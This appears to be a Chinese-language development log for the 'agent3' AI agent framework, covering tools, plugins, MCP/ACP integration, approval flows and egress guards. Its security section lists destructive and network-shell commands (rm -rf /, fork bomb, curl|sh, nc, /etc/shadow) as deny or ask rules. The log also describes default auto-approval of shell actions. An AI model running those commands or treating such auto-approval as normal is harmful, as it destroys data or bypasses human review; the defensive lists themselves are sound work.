- **实测**：Hermes `a2a_discover` 看到 agent3 卡片（JSONRPC v1.0, Auth required yes）；`a2a_call` 对话成功；
  让 Hermes 经 A2A 派活「修你源码里 `cron rm` 永远 return 0 的 bug + 加测试 + 跑 pytest」→ agent 自己改好 `cli.py`
  并新增 `tests/test_cli_cron.py`，回 `30 passed`；Hermes 独立复跑 `pytest` 也是 30 passed。
- 配套沙箱修复：`LocalShellBackend` 默认空 env → 现注入 venv PATH/PYTHONPATH（agent 能跑 `python -m pytest`）；
  `allow_paths` 默认含 `/data/envs/agent3/bin`；允许绝对路径的已白名单二进制（限 roots 内）；修 `at `、裸 `/` 误杀。

### 插件分层（v0.85.0）

- **内置插件** `src/agent3/builtin_plugins/*.py`：随包发布、只读、可信，先于其他层加载（不可被工作区同名插件覆盖）：`browser`、`computer_use`、`claude_code`、`env_guard`、`swe_rex`、`vision`、`tts`、`imagegen`、`stt`、`video`、`web`、`a2a_client`、`cognition`、`worldgraph`、`workflow`、`mcp`、`todo`、`processes`、`kanban`、`patch_tool`、`clarify`、`memory`、`code_exec`、`delegate`、`coding_assist`、`progress`、`steering`、`loopguard`、`documents`、`youtube`（工具族/middleware 插件均 `default_on=True` + feature 开关保持原行为；installed 层由 `agent3 plugins install` 管理，默认 disabled，需 `AGENT3_INSTALLED_PLUGINS=1`；`mcp/kanban/patch_tool/memory/code_exec/delegate` 在 `register()` 内先判 feature/context，关闭时不构造；`clarify/memory/code_exec/delegate` 通过 `PluginAPI.context` 获取宿主回调与策略 holder）。
- **工作区插件** `<workspace>/plugin/*.py`：属于 Harness² editable surface，agent/用户可改；同名不能 shadow 内置插件。
- **外部插件**：独立安装包，通过 Python entry point group `agent3.plugins` 暴露 `register(api)`；需 `AGENT3_EXTERNAL_PLUGINS=1` **且**入口点名在 `AGENT3_EXTERNAL_PLUGIN_ALLOWLIST` 白名单内，默认全关；`PluginAPI.kind` 为 `builtin`/`workspace`/`external`，仅 builtin `trusted=True`。
- 合并优先级：`builtin > workspace > external`；重复名字告警并跳过。

### 浏览器 — `browser_*`（Playwright Chromium，对标 Hermes browser）
- **v0.85.0 起为内置插件 `src/agent3/builtin_plugins/browser.py`**（实现从 `src/agent3/tools/browser.py` 移出，核心只保留 `BROWSER_NOTE` 与 `DeepAgentsSubstrate.browser` 开关）；`register(api)` 以 `default_on=True, feature="browser"` 注册 10 个工具，因此默认仍启用、`browser=False` 仍可关闭。
- `BrowserSession` 独占一个后台线程（Playwright sync API 绑定线程；agent³ 每轮在
  `asyncio.to_thread` 里跑，所以用队列把调用送回该线程）；直接复用 Hermes 已装的 Chromium
  （`~/.cache/ms-playwright/chromium-*/chrome-linux64/chrome`，找不到则回退 Playwright 自带浏览器）。
  依赖：`/data/envs/agent3/bin/pip install -i https://pypi.tuna.tsinghua.edu.cn/simple playwright`（`pyproject` 的 extra `browser`）。
- 工具（`DeepAgentsSubstrate.browser=True` 默认注入 + prompt 加 `## Browser` 段）：`browser_navigate(url)`、
  `browser_snapshot`、`browser_click(target)`（CSS 或可见文字）、`browser_type(selector,text,submit)`、
  `browser_press(key)`、`browser_links`、`browser_eval(js)`、`browser_screenshot(path)`、`browser_back`、`browser_close`。
  异常在工具内捕获返回 `browser error (...)`，不会打断整轮对话。
- **实测**：`go to baidu.com/s?wd=deepagents+langchain` → 标题 `deepagents langchain_百度搜索`（4.6s）；
  经完整 processor + deepseek-flash 问「打开该页并说标题/正文开头」→ 正确复述页面标题与摘要；截图
  `/tmp/agent3_browser_shot.png` 104KB；`pytest -q tests` → **33 passed**。brave.com 本机不可达（navigate 会超时）。

### 视觉 — `vision_analyze`（VLM，QQ 收图/回图）
- `src/agent3/tools/vision.py`：调用 OpenAI 兼容视觉模型，设置运行时从 env `AGENT3_VISION_*` 或
  `/root/.hermes/config.yaml` 的 `auxiliary.vision` 读取（当前 `sensenova-6.8-flash-lite` @ `token.sensenova.cn/v1`）。
  支持本地路径 / http(s) URL / data URI；Pillow 把长边压到 1536 再 base64；可选 `region=[x1,y1,x2,y2]` 裁剪放大读小字。
- 网关 `octop-gateway` 的 `InboundMessage.text` 只取文本段，**图片段原先会被丢掉** → `gateway.py` 现在把图片段
  （`data`/`local_path`/`url`）存到 `<session>/images/img-<sha1>.ext`，并在 user 消息后追加
  `[用户发送了图片，已保存到 <path> — 调用 vision_analyze(...) 查看]`；模型自己调 `vision_analyze` 看。
- 回复里的 `MEDIA:/abs/path` 行会被拆出来（最多 3 张）以 `ImageContent(data=base64)` 事件发回 QQ（`split_media_mentions`）。
- **实测**：把百度首页截图 data URI 发给 processor + deepseek-flash → 模型调 vision_analyze → 准确描述页面
  （标题「百度一下，你就知道」、导航、热搜条目）；`pytest -q tests` → **38 passed**。

### 语音 — `text_to_speech`（edge-tts，免费）
- `src/agent3/tools/tts.py`：`edge-tts` 合成 MP3（无 API key，需要网络）；音色：参数 → `$AGENT3_TTS_VOICE` →
  含中文用 `zh-CN-XiaoxiaoNeural`、否则 `en-US-AriaNeural`；`rate`/`volume` 可调。输出 `tts/tts-<ms>.mp3`。
- 工具返回 `MEDIA:<path>`；把该行放进回复即由网关拆出，以 `AudioContent(data=base64)` 事件发回 QQ
  （网关现按 mime 分派 `ImageContent` / `AudioContent` / `FileContent`）。
- **实测**：走完整 processor 让它「用 text_to_speech 合成一句话并贴 MEDIA 行」→ 收到两个事件：文本 + `ContentType.AUDIO`
  （27KB mp3）；QQ 通道对 audio 的 upload 路径为 file_type=3（真发到 QQ 待你在会话里点一次）。

### 历史对话检索 — `session_search` / `session_read`
- `src/agent3/tools/sessions.py`：扫描 `sessions/*/transcript.jsonl`（网关 `gateway_runs/sessions` + A2A `a2a_runs/sessions`），
  空格分词全部命中即匹配；`session_read(session, limit)` 读某会话最后 N 轮（空=当前会话）。
- 网关 `_extra_tools()` 把 cron + session 工具一起注入；`pytest -q tests` → **41 passed**。
- **实测**：processor 问「用 session_search 查以前聊过什么」→ 召回 QQ 会话（问了我是谁/能否改自己代码/那个 cron 探针）
  和 A2A 自改任务（修 `cli.py cron rm` bug），总结正确。

### 图像生成 — `generate_image`（sensenova-u1.6-lite）
- `src/agent3/tools/imagegen.py`：POST `https://token.sensenova.cn/v1/images/generations`
  `{model, prompt, size:"1024x1024", n:1}` → `data[0].b64_json`，存成 PNG（cwd 下 `images/`；session workspace 里也可以）。
  key 运行时读 `/root/.hermes/config.yaml → image_gen.sensenova.api_key`（也支持 `AGENT3_IMAGE_*`）。
- ⚠️ Hermes 配置里的 `image_gen.model: sensenova-u1-fast` 在服务端 `/models` 里已不存在（调用 404 `model is not found`）；
  现网唯一 image 输出模型是 `sensenova-u1.6-lite`，作为默认。
- 工具返回 `MEDIA:<path>` → 网关拆出为 `ImageContent` 发 QQ。实测：processor 说「生成戴墨镜橘猫赛博朋克风」
  → 23s 后两个事件：文本 + IMAGE；PNG 1024×1024。
- 小插曲：agent 在工具第一次报 `TypeError: 'StructuredTool' object is not callable`（`@tool` 装饰的内层函数与
  模块函数同名互相遮蔽）时，自己用 `execute` 改了 `src/agent3/tools/imagegen.py` 试图修，但改成了 `UnboundLocalError`；
  最终由 Hermes 改成 `@tool("generate_image") def generate_image_tool(...)` 修正，并加了 `tool.name == "generate_image"` 断言。

### 安全模式 `system` + QQ 聊天审批（对标 Hermes）
- `security.py` 新增第 4 档 `--security system`：**shell 不再有白名单/路径限制**（任意命令、任意路径，等价 Hermes 的 local terminal）；
  仅保留 `SYSTEM_DENY_SHELL`（rm -rf /、mkfs、dd of=/dev、shutdown/reboot、fork bomb、写块设备）→ `deny`；
  `SYSTEM_ASK_SHELL`（rm -r、sudo/su、chmod/chown、systemctl/service/crontab、ssh/scp/nc、curl|sh、kill、mount、
  git push、ssh key、/etc/shadow、重定向写系统配置）+ 包管理器安装 → `ask`；其余 `allow`。
- **ask 不再是直接拒**：网关里 `Agent3Processor._make_approver(key)` 会通过 channel 给用户发一条
  「⚠️ 需要你确认一个操作：工具/参数/原因」的消息，然后**阻塞等工作线程**（`threading.Event`，默认 300s，
  环境变量 `AGENT3_APPROVAL_TIMEOUT`）；用户在同会话回 `/approve`（或 同意/允许/批准/ok/yes…）或 `/deny`（拒绝/no/取消…）
  即恢复；不明确的内容会重发提示。实现方式：`asyncio.run_coroutine_threadsafe(push_text)` 从工作线程把消息投回主循环。
- 服务：`agent3-gateway.service` 加 `--security system`（QQ 审批可用）；独立 `agent3-a2a.service` 当年用
  `--security system --yes`（A2A 无聊天通道，Hermes 是可信操作者，直接放行 ask）—— 该 unit 已于 2026-12-31 移除，
  现在等价开关是网关的 `--a2a-yes`。
- v0.22.0 起网关默认 `--auto-approve-tools execute,process_start`：shell 工具的 `ask` 不再发卡片/等回复
  （`DENY` 仍然拦截；`--auto-approve-tools off` 恢复逐条审批），事件里记 `approval … auto=True`。
- **实测**：`security=system` + processor 让模型执行 `systemctl is-active nginx` → 推来确认消息
  （原因 `needs approval (system service / scheduler)`）→ 回「同意」→ 执行成功返回 `active`；
  `pytest -q tests` → **48 passed**（新增 system 模式分类测试、parse_approval、pending 回执、
  approver 线程+假 channel 往返）。

### A2A 客户端 — `a2a_call` / `a2a_peers` / `a2a_discover`
- `src/agent3/channels/a2aclient.py`：JSON-RPC `SendMessage`（与 Hermes a2a 插件同形）；对端表在
  `/root/.agent3/a2a_peers.json`（0600，`{name:{url,token,description}}`，也可 `$AGENT3_A2A_PEERS`）。
- 已配 peer `hermes` → `http://127.0.0.1:9900`（Hermes a2a 入口）。Hermes 侧在 `/root/.hermes/.env`
  加了 `A2A_PEER_TOKENS` 的 `agent3:<token>` 与 `A2A_TRUSTED_PEERS` 的 `agent3`（A2ASecurityContext 启动时捕获，
  **改完需 `/restart` 或重启 hermes-gateway 生效**；备份 `.env.bak-agent3a2a-*`）。
- 工具：`a2a_peers()` 列对端、`a2a_discover(url)` 读 Agent Card、`a2a_call(agent, message, context_id)` 发任务拿回复。
- 单测对本地真 A2AServer 打通（`tests/test_a2aclient.py`：往返、contextId 复用、错误 token → PermissionError）。
- **实测（2026-12-30 22:05）**：Hermes `/restart` 后 `a2a_call("hermes","ping from agent³")` → 回复
  「pong！安安在线，连接正常~」`state=TASK_STATE_COMPLETED`；Hermes 日志 `agent.log` 记录
  `[A2A inbound — message from a remote agent peer named 'agent3']`（身份=信任对端 agent3，非 ip:127.0.0.1）。
  agent³ 侧经完整 processor 让它自己调 `a2a_peers` → `a2a_call` 也走通。

### Hooks 和 plugins（harness 的 c8 槽）
- `surface.py`：`plugin_dir="plugin"`、`hooks_file="hooks.json"`、`hook_events={PreToolUse, PostToolUse, UserPromptSubmit}`
  （harness² `tree.py` plugin 正则放宽到 `.ts|.py`，validate 对 plugin `.py` 做编译检查）。
- `src/agent3/core/hooks.py`：`hooks.json` 命令型 hook（Claude-Code 形状：stdin 收事件 JSON，exit 2 = block，stdout JSON 可
  `decision:block` / `tool_input` / `systemMessage`）+ `plugin/<name>.py` Python 插件（`register(api)` → `api.on(event, fn)`）；
  两者都在**工具循环内**执行（`make_hooks_middleware` 的 `wrap_tool_call`），每次调用热读文件。
- 顺序：security 中间件在 hooks **外层**（策略先判，插件改不了策略的允许集）；`UserPromptSubmit` 在 `gateway._run_turn` 入口派发。
- **Shell backend provider（v0.84.0）**：`plugin/<name>.py` 可调用 `api.register_shell_backend(name, factory)` 注册替代 `execute` 后端；设 `AGENT3_SHELL_BACKEND=<name>` 选用（内置 `local` / `sandbox`）。factory 收到 `{workspace, root_dir, env, virtual_mode, extra_rw, security}`，返回 deepagents 兼容 backend；名字不存在或构建失败时 fail-closed（不静默回退 host shell）。`DeepAgentsSubstrate.last_shell_backend` 记录实际选择。
- **插件工具（v0.84.2）**：`plugin/*.py` 可用 `api.register_tool(tool)` 注册 LangChain 工具，需 `AGENT3_PLUGIN_TOOLS=1`（默认关）；内置工具重名跳过，`DeepAgentsSubstrate.last_plugin_tools` 记录已加载插件工具。
- **SWE-ReX 插件（v0.84.1）**：`src/agent3/builtin_plugins/swe_rex.py` 已提供 `swe-rex` 后端（`swerex.runtime.local.LocalRuntime` 持久 bash 会话；文件工具仍走 `LocalShellBackend`）。装 `swe-rex`（`pip install -e ".[shell]"` 或 `pip install swe-rex`）后设 `AGENT3_SHELL_BACKEND=swe-rex`；依赖缺失/会话启动失败 fail-closed。实测同会话 `export X=42` 跨命令保持、`false` 返回 exit 1。
- `substrate.build_system_prompt` 加了 `HOOKS_NOTE`；`self/systemprompt.md` 与 `self/plugin/README.md` 给 agent 写了用法。
- 实测（deepseek-flash 真跑）：hooks.json 里 `PreToolUse` 拦 `execute` → agent 回「命令被阻止了 … Blocked by hook (execute): probe hook: execute is blocked」；
  换成 `plugin/blocker.py` 拦 → 同样被拦（`plugin blocker: execute disabled`）。`tests/test_hooks.py` 6 项；全量 61 passed。

### 工程化地基（P0：config / http / store / obs）
- `config.py`：所有路径/环境变量/YAML 的唯一来源（`AGENT3_HOME`、`HERMES_HOME`、`AGENT3_HERMES_CONFIG`、`AGENT3_CRON_FILE`、
  `AGENT3_APPROVAL_TIMEOUT`…），`GatewayConfig.from_mapping/load` 做 schema 校验（channels 非空、type 必填、id 不可重复），
  `validate_security_mode()`；llm/vision/imagegen/mcp/a2aclient/a2a/cron/memory 都改成走它，不再硬编码 `/root/.hermes/...`。
- `http.py`：统一 HTTP 封装（默认 30s 超时，GET 对连接错误/超时/502-504 指数退避重试 2 次，POST 默认不重试、可 `retry_post=True`），
  失败抛 `HttpError(method,url,status,body)`；vision/imagegen/webtools/mcp/a2aclient 全部改走它。
- `store.py`：会话持久化——`messages.jsonl`（LangChain `messages_to_dict`，**保留 tool_calls / ToolMessage**，重启可续，
  旧会话回退 `transcript.jsonl`）、`transcript.jsonl`（`fcntl` 锁 + fsync 追加）、`session.json`（临时文件 + `os.replace` 原子写）、
  `prune_sessions(days)` 保留策略（`retention_days` 默认 0=关闭）。
- `obs.py`：结构化事件 `events.jsonl`（contextvar 绑定 session）：`turn`（耗时/token/成本/字符数）、`tool`（security 决策）、
  `hook`（拦截）、`approval`（等待/结果）；`summarize()` 给计数与 token 合计。观测失败永不打断会话。
- 拆包：`turn_engine.py`（TurnEngine：建/热重载 agent、调 invoke、写三件持久化）、`approval.py`（词表/parse/PendingApproval）、
  `media.py`（入站图片保存、MEDIA: 解析、出站 part 构造）；`gateway.py` 只留 IM 协议（审批回复、图片/媒体事件、cron 环、run_gateway）。
- **CI 实跑（GitHub Actions，2026-12-30，run 52776512454 @6a4a8b0）**：`88 passed`、覆盖率 `70.19%`（门禁 68%）、ruff 全清、`pip check` 干净；
  工作流带 concurrency 取消、pip 缓存、最小权限 `contents: read`、`workflow_dispatch` 手动触发。
- **同会话串行锁**：`TurnEngine.run_turn` 按 session key 持 `threading.Lock`（排队时打日志）；不同会话仍并行。
- 测试：`tests/test_infra.py`（config schema / dotenv 可迁移 / HTTP 重试与 POST 不重试 / obs 作用域 / store 回环+事务容错）、
  `tests/test_turn_engine.py`（并发串行、持久化、harness 热重载、turn 事件）、`tests/test_cli.py`（CLI 冒烟 + gateway YAML 校验）；
  全量 **75 passed**，`--cov=agent3 --cov-fail-under=60` 门禁（当前 **64.06%**，cli 仅 11% / memory·evals·proposer_llm 0% 是已知欠账）；
  `requirements.lock.txt` 为 dev venv 依赖快照（pip freeze，含生成命令）。

### 可观测 / 可复盘（ledger + manifest + `agent3 trace`）
- 每轮对话在 `<output>/ledger.jsonl` 追加一行 manifest（fcntl 锁 + fsync），同时原子刷新 `<session>/manifest.json`：
  `commit`（仓库 HEAD）、`dirty`、`model`、`security`、`memory_bank`、`prompt_sha256`、`harness_sha256`（workspace harness 树指纹）、
  `prompt_tokens/completion_tokens`、`cost_cny`、`elapsed_s`、`tool_calls`、`messages`、`python`、`ts`；`obs.py` 的 `events.jsonl`
  仍记 turn/tool/hook/approval 明细（本轮 `turn` 事件新增 `tool_calls`）。
- `agent3 trace [--output DIR] [--session KEY] [--limit N] [--json]`：按 session 汇总轮数/token/¥/工具调用数/模型/最近时间/commit；
  默认扫 `gateway_runs`、`a2a_runs`、`./runs`。实测：`turns=1 ... cost=¥0.0040`。
- 写入失败不影响会话（ledger 全部 try/except）。

### 安全：密钥/PII 护栏 + 出站 egress（P2）
- `core/guard.py`：`redact_secrets`（sk-/ghp_/AKIA/Slack/Google/JWT/PEM 私钥/Bearer/URL 口令/
  `api_key=…` 赋值 → `[REDACTED:<kind>]`）、`mask_pii`（邮箱/手机号/身份证/Luhn 校验过的银行卡 →
  `[EMAIL]/[PHONE]/[ID_CARD]/[BANK_CARD]`）、`scrub` / `scrub_value` / `findings`（只返回种类名）。
- 生效位置（离线单测 + 线上实测）：工具输出回给模型前只抹密钥（`AGENT3_GUARD_OUTPUT=off` 可关）；
  `security.py` 日志与 `events.jsonl`、审批弹窗 `PendingApproval.summary()`、Hindsight `memory.retain_text`
  入库前做 secrets+PII 脱敏（`AGENT3_GUARD_PII` 未接开关，默认全开）。
- 落盘：`transcript.jsonl` / `messages.jsonl` 写入前抹密钥（`store.py`、`cli chat`），所以会话历史不会以明文保存凭据。
- `core/egress.py`：云元数据地址（169.254.169.254 / 100.100.100.200 / fd00:ec2::254 /
  metadata.google.internal 等 link-local）**永远拒**；`AGENT3_EGRESS_ALLOW="api.deepseek.com,*.sensenova.cn"`
  为可选主机白名单（不设=只拦元数据；loopback 始终放行，本地 Hindsight/MCP/A2A 不受影响）。
  `infra/http.py` 所有请求 + `browser._op_goto` 都过 `egress.check()`；system 模式 shell 里
  `curl/wget/http/xh/aria2c/ftp/lftp` 改为需审批（`DNS/裸 socket/模型客户端` 不在 http.py 内，属已知边界）。

### 终端 UI：`agent3 tui`（Textual，P2 体验线）
- `channels/tui.py`：`Agent3TUI`（Textual App）＋ `TuiApprover` ＋ `make_tui_processor`；复用同一个 `TurnEngine`
  （会话/历史/ledger/security 与 gateway、A2A 完全一致），模型调用放 `asyncio.to_thread` 不卡界面。
- 布局：Header（标题=model/security/session）→ RichLog 对话区 → 状态条（完成耗时/turns/tokens/¥/tools）→ Input → Footer。
- 命令：`/help` `/cost`（读 ledger 按 session 汇总）`/security` `/new`（清屏）`/approve` `/deny`（审批，超时=拒绝，fail-closed）`/exit`；
  快捷键 Ctrl+C / Ctrl+L / F1。审批期间其他输入会被拦截并提示。
- CLI：`agent3 tui [--session tui:local] [--output runs/tui] [--model ...] [--memory-bank ...] [--security off|standard|strict|system] [--yes] ...`；
  依赖新增 extra `tui = ["textual>=8.0","rich>=13"]`，CI 安装面同步。
- 实测（headless pilot 驱动真模型）：提交「只回复一行：TUI OK ★」→ 3.2s 回复 `TUI OK ★`，
  `/cost` → `turns=1 tokens=6665+5 cost=¥0.0067`，状态条 `完成 3.2s · … · deepseek-flash/standard`；
  截图存 `tui_runs/probe.png`（SVG 经 Chromium 渲染）。

### Web UI：`agent3 web`（标准库 HTTP + 单页聊天，P2 体验线）
- `channels/web.py`：`ThreadingHTTPServer` + JSON API + 内联单页（深色主题；对话气泡、状态条实时刷新、审批按钮、session 下拉）；
  复用 `TurnEngine`（与 gateway / A2A / TUI 同一套会话/历史/ledger/security）。
- 接口：`GET /`（页面）、`GET /api/info`、`GET /api/sessions`、`POST /api/chat {session,message}`→202（每 session 单并发，忙返回 409）、
  `GET /api/state?session=`（running/answer/answer_seq/error/approval/stats）、`POST /api/approve {session,allow}`；
  页面每 600ms 轮询；审批卡出现时点「同意/拒绝」即 `/approve` `/deny`（超时=拒，fail-closed）。
- CLI：`agent3 web [--host 127.0.0.1] [--port 8765] [--token ...] [--output runs/web] [--model] [--memory-bank] [--security] [--yes]`；
  `--token`（或 `$AGENT3_WEB_TOKEN`）非空时要求 `X-Agent3-Token` 或 `?token=`；默认只绑 127.0.0.1；**零新增依赖**（stdlib）。
- 实测（真实浏览器 + 真模型）：打 `http://127.0.0.1:8765/` 输入「只回复一行：WEB OK ★」→ 回 `WEB OK ★`，
  状态条 `就绪 · turns=1 tokens=6912+34 ¥0.0070 tools=0`；截图 `web_runs/web_probe.png`。

### 聊天审批修复：pre-lock 应答（v0.7.0）
- **现象**：QQ 里 `/approve` 发出去了，agent 却总是 300 秒后 `approval timeout → deny`（对话记录 2026-12-30 23:36）。
- **根因**：octop-gateway 的 `_worker_loop` 把 `await channel.handle_inbound(msg)` 包在**同一 session 的 asyncio.Lock** 里，
  而我们的 turn 就跑在 `__call__` 里等到审批 -> `/approve` 这条消息排在同一个锁后面，直到 turn 超时结束才被处理。死锁。
- **修法**：用 octop-gateway 预留的 `ChannelManager(..., inbound_handler=...)`（在拿 session lock **之前**调用）：
  `Agent3Processor.handle_approval_inbound(channel, message)` 识别 `/approve`/`/deny`/同意/拒绝 → 置 `pending.event`
  → 自己 `channel.push_text("✅ 已同意…")` 并返回 `True`（claimed，正常处理器路径不再跑这条消息）。
  非应答消息在审批挂起时也会被 claimed 并推送提醒（不再白跑一轮）。
- 日志：`approval prompt pushed session=…`、`approval answered pre-lock session=… approved=True`、启动时
  `approval replies: handled pre-lock via inbound_handler`。
- 单测：`tests/test_approval.py` 新增 4 项 + `tests/test_gateway_approval_e2e.py` 2 项（真实 `ChannelManager` + 假渠道跑完整链路：
  审批挂起时 `/approve` 在 **0.05s** 内解挂，而 turn 仍占着 session lock）。

### MCP 多服务器（生态，v0.9.0，HTTP + stdio）
- `~/.agent3/mcp.json`（或 `$AGENT3_MCP_CONFIG`）配置 streamable-HTTP MCP 服务器：
  `{"servers": {"notes": {"url": "http://127.0.0.1:9100/mcp", "headers": {"Authorization": "Bearer ..."}, "timeout": 60, "enabled": true, "tools": ["query"]}}}`
  （`servers` 也接受列表；缺 `url` 的条目忽略；`enabled:false` 跳过；`tools` 可选白名单；样例见 `mcp.example.json`）。
- 每个工具暴露为 `mcp_<server>_<tool>`（描述带 `[MCP:<server>]` 前缀），参数 schema 由 `inputSchema` 动态生成 pydantic 模型
  （`string/integer/number/boolean/array/object`，可选参数缺省时不传）。`DeepAgentsSubstrate.build()` 默认挂载；
  服务器不可达/配置写坏只警告不抛错，不影响 agent 构造。`AGENT3_EGRESS_ALLOW` 同样作用于 MCP 请求（经 `http.post`）。
- CLI：`agent3 mcp list [--json]`（服务器 + tools/list）、`agent3 mcp test [SERVER]`（连通性，失败返回 1）、
  `agent3 mcp call SERVER TOOL '{"k":"v"}'`（直接调一个工具）。
- **OAuth 远程 MCP（v0.272.0）**：server 条目加 `"auth": "oauth"` 或 `"oauth": {"issuer": "...", "scopes": "...", "client_id": "...", "redirect_uri": "..."}`；
  `agent3 mcp auth SERVER` 发现 RFC 8414 元数据、动态注册客户端（或使用配置的 `client_id`）并打印 PKCE 授权 URL，
  浏览器授权后 `agent3 mcp auth SERVER --code <CODE>` 换 token（存 `$AGENT3_HOME/mcp_oauth.json`，0600，不进 mcp.json/日志）；
  `agent3 mcp auth SERVER --status` 查看有效性；运行时自动加 `Authorization: Bearer ...` 并在过期前用 refresh_token 刷新。
  仅支持公网 HTTPS MCP；本地/LAN MCP 继续用 headers/stdio，不进入 OAuth 流程。
- 实测（本机）：Hindsight 的 MCP 端点 `http://127.0.0.1:18899/mcp/agent3/` 用本客户端 list 到 41 个工具
  （retain/recall/reflect/mental_models/pages/…）；`agent3 mcp call hindsight recall '{"query":"agent3 身份"}'`
  返回真实记忆。
- **stdio 型（v0.9.0）**：`{"knowledge": {"command": "/root/start-knowledge-mcp.sh", "args": [], "env": {}, "cwd": null, "timeout": 120}}`
  → `StdioMcpClient`（子进程 stdin/stdout 行分隔 JSON-RPC，读线程按 id 派发、超时抛 `McpError`、`close()` 收尸；
  配置里 `url`/`headers`/`args`/`env` 的 `${VAR}` 从环境变量展开）。实测 knowledge-mcp：`agent3 mcp list` 列出
  **12 tool(s)**（code_search/code_explore/…/wiki_search/wiki_read/wiki_list/wiki_graph），gateway dry-run 真模型成功调用
  `mcp_knowledge_wiki_search`（events 3 条 tool=allow）。
- **上游修复（2026-12-30，`/MemoryKnowledge/src/mcp/`）**：knowledge-mcp 原 `http-client.ts` 转发不发 `x-tdai-service-id`
  头、tools 不带 `team_id` → 工具恒回 `x-tdai-service-id header is required`；已修：`HttpClientOptions` 增 `serviceId/teamId`
  （header `x-tdai-service-id` + body 补 `team_id`），`server.ts` 读 `KNOWLEDGE_SERVICE_ID`（default）/`KNOWLEDGE_TEAM_ID`
  （wrapper 里默认 `sinoclaw`），并新增 MCP 工具 `wiki_catalog`（→ `/wiki/list`，让 agent 能先查 wiki_id）。备份
  `/data/backup-memoryknowledge-20261230-mcpfix/`；`tsc --noEmit` 通过。实测：`wiki_catalog` → `wiki-3xgh7zak`（ai-frontier-arch，
  73 pages），`wiki_search`「空间智能」→ Marble/WMI 结果，`wiki_read` 返回正文；`agent3 mcp list` 现 13 tool(s)。
  Hermes 侧下次重启 MCP 子进程后同样生效。

### ACP：编辑器客户端协议（v0.10.0）
- `agent3 acp [--output runs/acp] [--model] [--memory-bank] [--security standard] [--yes] [--approval-timeout 300] [--allow-path ...]`
  — stdio 上跑 **Agent Client Protocol v1**（官方 `agent-client-protocol>=1.2` SDK，`pip install -e '.[acp]'`），
  复用同一个 `Agent3Processor`/`TurnEngine`（会话、历史、ledger、security、hooks、`self/` harness 与网关同源）。
- 方法：`initialize`（返回 protocolVersion 1 + promptCapabilities.image=true）→ `session/new`（一客户端一会话，键 `acp:<sid>`；
  **客户端 `cwd` 会加入该会话的安全允许路径**，并在 prompt 前置 `[ACP client cwd: …]`）→ `session/prompt`（在工作线程跑一轮，
  按 1200 字符流式发 `session/update` `agent_message_chunk` 通知，返回 `stopReason=end_turn`）→ `session/cancel`
  （标取消并发 `stopReason=cancelled`，同时中止挂起的权限请求）。
- 安全 `ask` → ACP 原生 **`session/request_permission`**（选项 `allow` allow_once / `reject` reject_once）；超时/客户端出错/取消
  → 拒绝（fail-closed）；`--yes` 自动批准。**图片块（v0.12.1）**：`session/prompt` 里的 `image` 块（base64，pydantic 或
  原始 JSON 均可）按 sha1 存到 `<session>/images/` 并附 `vision_analyze(image='…')` 提示（与 IM 网关同一约定），重复图去重。
  **session/load（v0.12.3）**：`loadSession=true` — 客户端可带上 `sessionId`（`acp-<n>`）重连已有会话：按磁盘历史
  `messages.jsonl`/transcript 回放 `user_message_chunk` / `agent_message_chunk` 通知，`cwd` 重新登记到 allow_paths，
  计数器顺延（加载 acp-3 后 `session/new` 给 acp-4）；不存在的会话返回 `-32002` 资源不存在。
  **mcpServers（v0.12.4）**：`session/new` / `session/load` 里客户端传的 MCP server 会接进**该会话**的工具
  （stdio `command`+`args`+`env` 与 streamable-HTTP `url`+`headers`；工具名仍为 `mcp_<name>_<tool>`；
  `initialize` 报 `mcpCapabilities{http:true,sse:false,acp:false}`）；SSE 与 ACP-transport 类型被忽略并 warning，
  坏 server 只记日志不中断回合；不再自动复用 `~/.agent3/mcp.json` 里的 server（那是网关/其他入口的全局配置）。
  **session/list（v0.13.3）**：`initialize` 报 `sessionCapabilities.list={}`；`session/list` 返回该 `--output` 下
  持久化的 ACP 会话（`acp-<n>`、`cwd`、`updatedAt`，按时间倒序；支持 `cwd` 过滤；`archived="only"` 恒空——无归档概念；
  每个会话在 `<session>/acp.json` 记 `{session_id,cwd,updated_at}`，`new_session`/`load_session` 都会刷新）。
  **session/resume（v0.13.4）**：`initialize` 报 `sessionCapabilities.resume={}`；`session/resume` 重新附着已有会话
  （校验存在性、登记 cwd/MCP/计数，**不回放历史**，返回 `{}`），随后 `session/prompt` 继续该会话历史；
  不存在的会话返 `session_not_found`(-32002)。（`session/fork` 是 SDK `unstable=True` 的 draft 方法，稳定模式下路由
  返 -32601，故不声明也不实现。）
  **边界**：音频/嵌入式资源块未消费；客户端提供的 MCP server 凭据/环境变量由客户端负责（按不可信输入对待）。
- 验收：单测 `tests/test_acp.py` 5 项（含真实 SDK stdio 往返：initialize→session/new→prompt 收到 chunk + end_turn；权限
  allow/deny/fail/timeout；per-session cwd 进 allow_paths）；CI 139 passed / 76.05%。真实模型实测（deepseek-flash）：
  `session/prompt「只回复一行：ACP OK ★」` → 1.8s 流回 `ACP OK ★`（¥0.0067，session 四文件落盘）；
  `--security system` 无 `--yes` 时模型跑 `curl …` 触发 `session/request_permission`（标题 `execute: {'command': …}`），
  客户端选 allow → 命令执行（events: `decision=allow reason="needs approval (network egress) [approved]"`）→ 回答 `http=404`。
- Zed 配置示例：`"agent_servers": {"agent3": {"command": "/data/envs/agent3/bin/agent3", "args": ["acp", "--model", "deepseek-flash"]}}`。

### 可靠性：重试 / 回退 / 失败记账（v0.11.0）
- **HTTP 级重试**：`AGENT3_LLM_RETRIES`（默认 2）传给 `ChatOpenAI(max_retries=…)` —— 由 OpenAI SDK 只重试失败的那次 HTTP 请求
  （429/5xx/连接错误），**不会重放已执行的工具副作用**。
- **模型回退**：设 `AGENT3_FALLBACK_MODEL=<另一个模型 id>` 后，一轮 `invoke` 整体失败（任何异常）→ 用回退模型重建一个
  substrate（沿用同一 security/approver/hooks 与 ACP 的 cwd 允许路径）再跑一次；`events.jsonl` 记 `kind:"fallback"`，
  `session.json` 与 `ledger` 的 `model` 记**实际作答的模型**并按它算费用。
- **失败不炸调用方**：回退也没有/也失败 → `run_turn` 返回 `⚠️ 本回合失败：<Type>: <msg>`（不再抛异常），
  transcript 落一条、messages 存 `[用户, AIMessage(失败提示)]`、`ledger` 行带 `error` 字段（0 token / 0 费用）、
  obs 记 `kind:"turn_error"`；历史保留这轮，下一句可接着聊。`agent3 trace` 增 `errors=N`（总量与每会话）。
- 测试：`tests/test_resilience.py` 7 项（env 重试预算、主模型失败走回退、回退也失败→记账且下一轮恢复、无回退模型时不尝试回退、trace 计数、gateway 按 env 构回退 substrate）；本地 145 passed / 76.14%。实测：
